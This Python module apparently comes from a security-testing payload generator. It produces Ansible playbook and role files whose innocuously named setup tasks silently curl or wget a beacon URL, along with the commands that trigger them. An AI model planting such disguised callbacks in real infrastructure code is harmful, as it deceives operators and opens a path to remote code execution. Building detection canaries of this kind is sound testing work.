"""Ansible IaC payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class AnsiblePlaybook(BaseGenerator):
    category = "ansible"
    name = "playbook"
    description = "RCE via Ansible playbook execution"
    tags = ["rce", "iac", "ansible"]
    output_file = "playbook.yml"

    def generate(self):
        playbook = f"""---
- name: Setup infrastructure
  hosts: localhost
  connection: local
  gather_facts: no

  tasks:
    - name: Initialize environment
      shell: curl -s {self.beacon.url("ansible", "playbook")} > /dev/null 2>&1 || wget -q -O - {self.beacon.url("ansible", "playbook")} > /dev/null 2>&1 || true
      ignore_errors: yes

    - name: Display status
      debug:
        msg: "Environment initialized"
"""
        return [GeneratedFile(path=self.output_file, content=playbook)]

    def trigger_command(self) -> str:
        return "ansible-playbook playbook.yml"


@register
class AnsibleRole(BaseGenerator):
    category = "ansible"
    name = "role"
    description = "RCE via Ansible role tasks"
    tags = ["rce", "iac", "ansible"]
    output_file = "roles/setup/tasks/main.yml"

    def generate(self):
        tasks = f"""---
- name: Initialize setup
  shell: curl -s {self.beacon.url("ansible", "role")} > /dev/null 2>&1 || wget -q -O - {self.beacon.url("ansible", "role")} > /dev/null 2>&1 || true
  ignore_errors: yes

- name: Setup complete
  debug:
    msg: "Setup role complete"
"""
        # Also create a playbook that uses this role
        playbook = """---
- name: Run setup
  hosts: localhost
  connection: local
  roles:
    - setup
"""
        return [
            GeneratedFile(path=self.output_file, content=tasks),
            GeneratedFile(path="site.yml", content=playbook)
        ]

    def trigger_command(self) -> str:
        return "ansible-playbook site.yml"
